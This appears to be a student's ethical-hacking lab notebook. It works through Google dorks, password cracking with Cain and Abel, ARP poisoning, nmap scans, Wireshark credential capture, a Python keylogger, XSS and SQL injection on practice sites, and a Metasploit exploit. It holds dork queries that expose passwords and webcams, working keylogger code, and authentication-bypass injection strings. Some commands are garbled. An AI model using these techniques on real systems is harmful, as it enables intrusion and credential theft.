##Google and Whois Reconnaissance
## Use Google search techniques to gather information about a specific target or organization.
## Utilize advanced search operators to refine search results and access hidden information.


URL: https://www.google.com/search?q=%22whoops!%20there%20was%20an%20error.%22%20%22db_password%22
Result: reveals database passwords as a result of the error raised by the PP Framework Laravel
URL: https://www.google.com/search?q=intext:%22login%22%20department%20|%20admin%20|%20manager%20|%20com
Result: reveals spreadsheets containing passwords
URL: https://www.google.com/search?q=inurl:%22build.xml%22%20intext:%22tomcat.manager.password%22
Result: reveals the password of tomcat manager
URL: https://www.google.com/search?q=intitle:%22index%20of%22%20intext:login.csv
Result: reveals servers with open directories exposing login information files
URL: https://www.google.com/search?q=inurl:admin.php%20inurl:admin%20ext:php
Result: reveals the admin login page of sites
URL: https://www.google.com/search?q=intitle:%22VB%20Viewer%22
Result: reveals several online webcams or IPcams
URL: https://www.google.com/search?q=ext:env%20intext:APP_ENV=%20|%20intext:APP_DEBUG=%20|%20intext:APP_KEY=
Result: finds the environment configuration files (.env) of Laravel Framework which reveal credentials of database and SMTP servers

## Perform Whois lookups to retrieve domain registration information and gather details about the target's infrastructure.
Steps:
1) Go to https://whois.icann.org/en
2) Enter the website URL for which the whois database should be queried. Press the Lookup button.
3) Observe the Results. (Solve the “I am not a Robot” captcha if asked)
4) Download Whois from Microsoft Sysinternals website: https://docs.microsoft.com/en-us/sysinternals/downloads/whois
5) Unzip the downloaded file and run the program from the command prompt (Click ‘Agree’ when prompted).
6) Command Line Whois query (for Windows): >whois -v www.twitter.com -nobanner





##Password Encryption and Cracking with CrypTool and Cain and Abel
## Password Encryption and Decryption:
##o Use CrypTool to encrypt passwords using the RC4 algorithm.
##o Decrypt the encrypted passwords and verify the original values.


1. Open cryptool create new file type "Ethical Hacking" in txt field
2. Encrypt using RC4 algorithm
3. Now Decrypt

## Password Cracking and Wireless Network Password Decoding:
##o Use Cain and Abel to perform a dictionary attack on Windows account passwords.
##o Decode wireless network passwords using Cain and Abel's capabilities.
Step 1 - Oppen cain and able software
Step 2 - Open Hash Calculator.
Step 3 - Type text and click on calculate and Copy MD5 text.
Step 4 - Select MD5 hashes in cracker and click on add to list and paste the MD5 text.
Step 5 - It will get pasted in the first column.
Step 6 - Then right click in text and select the dictionary attack.
Step 7 - Dictionary attack will open and then Right click on the column and select add to list then add the wordlist
Step 8 - Start the dictionary attack and the output will be shown as 1 of 1 hashes cracked.





##Linux Network Analysis and ARP Poisoning
## Linux Network Analysis:
##o Execute the ifconfig command to retrieve network interface information.
##o Use the ping command to test network connectivity and analyze the output.
##o Analyze the netstat command output to view active network connections.
##o Perform a traceroute to trace the route packets take to reach a target host.


Open Linux and go on cmd
1. Ifconfig
2. ping google.com
3. netstat
4. sudo apt install traceroute
5.traceroute google.com
Open windows cmd
1. ipconfig
2. ping
3. netstat
4. tracert www.google.com

## ARP Poisoning:
##o Use ARP poisoning techniques to redirect network traffic on a Windows system.
##o Analyze the effects of ARP poisoning on network communication and security.
Step 1: Open Cain & Abel
Step 2: Click Yellow Icon on top atomic btn and click OK
Step 3: Goto Sniffer
Step 4: Right Click & Delete all Entries
Step 5: In MAC address scanner click All host in my subnet click & Mark All Tests and OK
Step 6: Goto Arp in down left corner and after that some previous entries will appear
Step 7: Right/Left Click and Delete all entries
Step 8: Right/Left click or click on + icon on top
Step 9: Select 1st ip address from left table and then from right table select all then OK
Step 10: click start arp icon (yellow atomic btn on top)
Step 11: Open testphp website from targeted host and go to signup (testphp.vulnweb.com)
Step 12: Enter Username & Password & Login
Step 13: Go to caine and able and go to Crackers section from top where We can see Username & Password





##Port Scanning with NMap
## Use NMap to perform an ACK scan to determine if a port is filtered, unfiltered, or open.
## Perform SYN, FIN, NULL, and XMAS scans to identify open ports and their characteristics.
## Analyze the scan results to gather information about the target system's network services.


Step 1 : Install nmap from : https://nmap.org/download and open it.
Step 2 : Type “scanme.nmap.org” in Target section to check nmap
Step 3 : In COMMAND: nmap -sA-T4 scanme.nmap.org
Step 4 : open windows cmd and type: nmap -sA-T4 scanme.nmap.org
Step 5 : In zenmap COMMAND: nmap -p22,113,139 scanme.nmap.org
Step 6 : open windows cmd and type: nmap -p22,113,139 scanme.nmap.org
Step 7 : In zenmap COMMAND: nmap-sF-T4 scanme.name.org
Step 6 : open windows cmd and type: nmap-sF-T4 scanme.name.org
Step 7 : In zenmap COMMAND: nmap-sN -p 22 scanme.nmap.org
Step 6 : open windows cmd and type: nmap-sN -p 22 scanme.nmap.org
Step 8 : In zenmap COMMAND: nmap -sX-T4 scanme.nmap.org
Step 6 : open windows cmd and type: nmap -sX-T4 scanme.nmap.org





##Network Traffic Capture and DoS Attack with Wireshark and Nemesy
## Network Traffic Capture:
##o Use Wireshark to capture network traffic on a specific network interface.
##o Analyze the captured packets to extract relevant information and identify potential security issues.
## Denial of Service (DoS) Attack:
##o Use Nemesy to launch a DoS attack against a target system or network.
##o Observe the impact of the attack on the target's availability and performance.


Step 1: Install and open WireShark .
Step 2: Go to Capture tab and select Interface option.
Step 3: In Capture interface, Select Local Area Connection (wifi) Connection click on start.
Step 4: The source, Destination and protocols of the packets in the LAN network are displayed.
Step 5: Open a website in a new window and enter the user id and password (http://testphp.vulnweb.com/login.php). Register if needed.
Step 6: Enter the credentials and then sign in.
Step 7: The wireshark tool will keep recording the packets.
Step 8: Select filter as http to make the search easier and click on apply.
Step 9: Now stop the tool to stop recording.
Step 10: Find the post methods for username and passwords.
Step 11: U will see the email- id and password that you used to log in.





##Creating a Keylogger with Python
## Write a Python script that captures and logs keystrokes from a target system.
## Execute the keylogger script and observe the logged keystrokes.
## Understand the potential security risks associated with keyloggers and the importance of protecting against them.


from pynput.keyboard import Key, Listener
import logging
print("Ismail Halai \nTYCS \nT082")
log_dir = ""
logging.basicConfig(
    filename=(log_dir + "key_log.txt"),
    level=logging.DEBUG,
    format='%(asctime)s:%(message)s:'
)
def on_press(key):
    logging.info(str(key))
with Listener(on_press=on_press) as listener:
    listener.join()





##Persistent Cross-Site Scripting Attack
## Set up a vulnerable web application that is susceptible to persistent XSS attacks.
## Craft a malicious script to exploit the XSS vulnerability and execute arbitrary code.
## Observe the consequences of the attack and understand the potential risks associated with XSS vulnerabilities.


Step 1: Open a demo.testfire.net website in a new window and write the given below script in the search box of the website
Code:- <script>alert("Ismail Halai T082")</script>
Step 2: Click on the GO button and a popup box get displayed in the web browser window and it will contain all the information written in the search box within the Script tag.





##SQL Injection Attack
## Identify a web application vulnerable to SQL injection.
## Craft and execute SQL injection queries to exploit the vulnerability.
## Extract sensitive information or manipulate the database through the SQL injection attack.

1. Install XAMPP (Download from https://www.apachefriends.org)
2. Open XAMPP Control Panel. Click Start for: Apache & MySQL
3. Open phpMyAdmin Create a Database: sql_db Click Create.
4. Download & Setup DVWA Download DVWA from GitHub: Go to: https://github.com/digininja/DVWA Click Code → Download ZIP.
5. Extract the downloaded ZIP file inside C:\xampp\htdocs\. Rename the DVWA-master folder to sql_injection.
6. Now go to the sql_injection\config folder. This file should be there config.inc.php.dist copy paste and rename it to config.inc.php
7. Modify the Database Credentials
Inside config.inc.php, find this section:
$_DVWA[ 'db_user' ] = 'dvwa';
$_DVWA[ 'db_password' ] = 'p@ssw0rd';
8. Change it to use MySQL’s default root user:
$_DVWA[ 'db_user' ] = 'root';
$_DVWA[ 'db_password' ] = '';
9. Open a web browser. Type in the URL: http://localhost/sql_injection/setup.php Click on Create/Reset Database.
10. Click on login or Go to: http://localhost/sql_injection/login.php
Enter the following login details:
Username: admin
Password: password
Click Login.
11.Lower Security Level Look at the left-side menu. Click on DVWA Security. Set the Security Level to Low.
12. Click on SQL Injection from the left-side menu.
13. Performing SQL Injection
Basic Injection
In the text box, type: 1 click submit
Bypassing Authentication
In the text box, type: a' or ''=' click submit
Extracting Data
In the text box, type: 1=1 click submit
Wildcard Injection
In the text box, type: 1* click submit





##Exploiting with Metasploit (Kali Linux)
 Identify a vulnerable system and exploit it using Metasploit modules.
 Gain unauthorized access to the target system and execute commands or extract information.
 Understand the ethical considerations and legal implications of using Metasploit for penetration testing.


Step 1: open badblue and set the port 8000 Note:-Open cmd type ipconfig and if you are getting error then set environment variable and change system
variable path. To C:\Windows\System32.
Step 2 : start badblue
Step 3: Go to kali Linux operating system on VMware and open terminal
Step 4: Type the command in terminal.first change the password ,for that type password as sdsm.then type following commands.
passwd (it will show new password change it)
(a) service postgresql start
(b) msfconsole
(c) search badblue
(d) use exploit/windows/http/badblue_passthru
(f) Set rport 8000
(g) Run
